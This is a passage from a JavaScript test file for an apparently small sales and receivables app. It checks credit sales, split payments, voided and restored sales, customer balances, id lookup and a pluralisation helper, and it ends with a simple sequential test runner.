        );
      }
      var a = sell(6900, "2026-12-22T20:00:00.000Z");
      var p1 = pay([[a, 6000]], "2026-12-22T23:57:00.000Z"),
        p2 = pay([[a, 900]], "2026-12-22T23:57:30.000Z");
      igual(balances(p1), [6900, 900, 900], "first payment: $9 left");
      igual(balances(p2), [900, 0, 0]);
      // later sales and payments don't rewrite the earlier receipts
      var b = sell(5000, "2026-12-23T10:00:00.000Z"),
        c = sell(2000, "2026-12-23T11:00:00.000Z");
      var p3 = pay(
        [
          [b, 1000],
          [c, 500],
        ],
        "2026-12-23T12:00:00.000Z"
      );
      igual(balances(p1), [6900, 900, 900]);
      igual(balances(p3), [7000, 5500, 4000, 1500]);
      // voiding a sale later leaves the receipts of before as they were, and the later ones without that sale
      D.anularVenta(b.id, "prueba");
      D.venta(b.id).anuladaEn = p3.aplicacionesAnuladas[0].anuladoEn = "2026-12-23T13:00:00.000Z";
      var p4 = pay([[c, 1500]], "2026-12-23T14:00:00.000Z");
      igual(balances(p1), [6900, 900, 900]);
      igual(D.paymentBalances(p3).anterior, 7000);
      igual(balances(p4), [1500, 0, 0]);
    });
  }
);
check(
  "Voiding a sale voids its payments; a payment over two tickets only loses that part; undoing it puts them back",
  function () {
    var LP = newContext(),
      D = LP.datos;
    return D.iniciar().then(function () {
      var x = varDe(LP, "Coca-Cola");
      function sell(info) {
        return D.registrarVenta({ tipo: "venta", clienteId: "CL-1003", lineas: [line(LP, x, 1, 5000)] }, info);
      }
      var one = sell({ metodo: "Efectivo", recibido: 2000 }),
        a = one.venta,
        b = sell({ metodo: "Crédito" }).venta;
      var both = D.registrarPago({
        clienteId: "CL-1003",
        monto: 4000,
        metodo: "Zelle",
        aplicaciones: [
          { ventaId: a.id, ticket: a.ticket, monto: 3000 },
          { ventaId: b.id, ticket: b.ticket, monto: 1000 },
        ],
      });
      function onTicket(v) {
        return D.salePayments(v.id).map(function (y) {
          return [y.pago.id, y.monto];
        });
      }
      var list = [
        [one.pago.id, 2000],
        [both.id, 3000],
      ];
      igual(onTicket(a), list);
      D.anularVenta(a.id, "prueba");
      igual(one.pago.anulado, true);
      igual([both.anulado, both.monto, both.aplicaciones.length], [false, 1000, 1]);
      igual([D.salePaid(a.id), D.salePaid(b.id), D.saldoCliente("CL-1003")], [0, 1000, 4000]);
      igual(onTicket(a), list, "the voided ticket still lists what had been paid");
      igual(onTicket(b), [[both.id, 1000]]);
      a.anuladaAqui = true;
      a.previaAnulacion = { estado: "abierta", anuladaEn: null, motivoAnulacion: "" };
      igual(D.revertVoid(a.id), true);
      igual([one.pago.anulado, both.monto, D.salePaid(a.id), D.salePaid(b.id)], [false, 4000, 5000, 1000]);
    });
  }
);
check("receivables() says the same as asking customer by customer: partial, voided, nothing owed", function () {
  var LP = newContext(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var x = varDe(LP, "Coca-Cola"),
      cs = D.clientes()
        .filter(function (c) {
          return c.id !== "CL-0000";
        })
        .slice(0, 4);
    function sell(c, boxes, day) {
      var v = D.registrarVenta(
        { tipo: "venta", clienteId: c.id, lineas: [line(LP, x, boxes)] },
        { metodo: "Crédito" }
      ).venta;
      v.fecha = day + "T12:00:00.000Z"; // the oldest goes first, whatever the order they were saved in
      return v;
    }
    sell(cs[0], 2, "2026-11-20");
    sell(cs[0], 1, "2026-10-01");
    D.registrarPago({ clienteId: cs[0].id, monto: 100, metodo: "Efectivo" });
    D.anularVenta(sell(cs[1], 3, "2026-11-01").id, "test");
    var paid = sell(cs[2], 1, "2026-11-02");
    D.registrarPago({ clienteId: cs[2].id, monto: paid.total, metodo: "Efectivo" });
    var owes = D.receivables();
    D.clientes().forEach(function (c) {
      var r = owes(c.id);
      igual(r.saldo, D.saldoCliente(c.id), "saldo " + c.id);
      igual(r.dias, D.customerAge(c.id), "dias " + c.id);
      igual(r.cobrable, D.ventasCobrables(c.id).length > 0, "cobrable " + c.id);
      igual(
        r.ventas.map(function (v) {
          return v.id;
        }),
        D.salesWithBalance(c.id).map(function (v) {
          return v.id;
        }),
        "ventas " + c.id
      );
    });
    igual(owes(cs[0].id).ventas.length, 2);
    igual(owes(cs[2].id).saldo, 0);
    cierto(owes(cs[1].id).saldo === 0, "a voided sale is not owed");
  });
});
check("venta(id) follows the list however it changes: added, removed, replaced, reordered", function () {
  var D = newContext().datos,
    l = D.ventas();
  function at(id) {
    var v = D.venta(id);
    return v && v.n;
  }
  l.length = 0;
  l.push({ id: "a", n: 1 }, { id: "b", n: 2 }, { id: "c", n: 3 });
  igual([at("a"), at("b"), at("c"), at("z")], [1, 2, 3, null]);
  l.push({ id: "d", n: 4 });
  igual(at("d"), 4);
  l.splice(1, 1);
  igual([at("a"), at("b"), at("c"), at("d")], [1, null, 3, 4]);
  l.splice(0, 1); // same length as before the push: only the last one tells the difference
  l.push({ id: "e", n: 5 });
  igual([at("a"), at("c"), at("d"), at("e")], [null, 3, 4, 5]);
  l[0] = { id: "c", n: 33 };
  igual(at("c"), 33);
  l.reverse();
  igual([at("c"), at("d"), at("e")], [33, 4, 5]);
});
check("plural()", function () {
  var U = newContext().util;
  igual(U.plural(1, "parada", "paradas"), "1 parada");
  igual(U.plural(0, "pago", "pagos"), "0 pagos");
  igual(U.plural(3, "día", "días"), "3 días");
});

/* ---------------- Ejecutar ---------------- */
(function next(i) {
  if (i >= queue.length) {
    console.log("\n" + ok + " ✓   " + bad + " ✗");
    process.exit(bad ? 1 : 0);
  }
  var name = queue[i][0];
  Promise.resolve()
    .then(queue[i][1])
    .then(
      function () {
        ok++;
        console.log("✓ " + name);
      },
      function (e) {
        bad++;
        console.log("✗ " + name + "\n    → " + (e && e.message));
      }
    )
    .then(function () {
      next(i + 1);
    });
})(0);
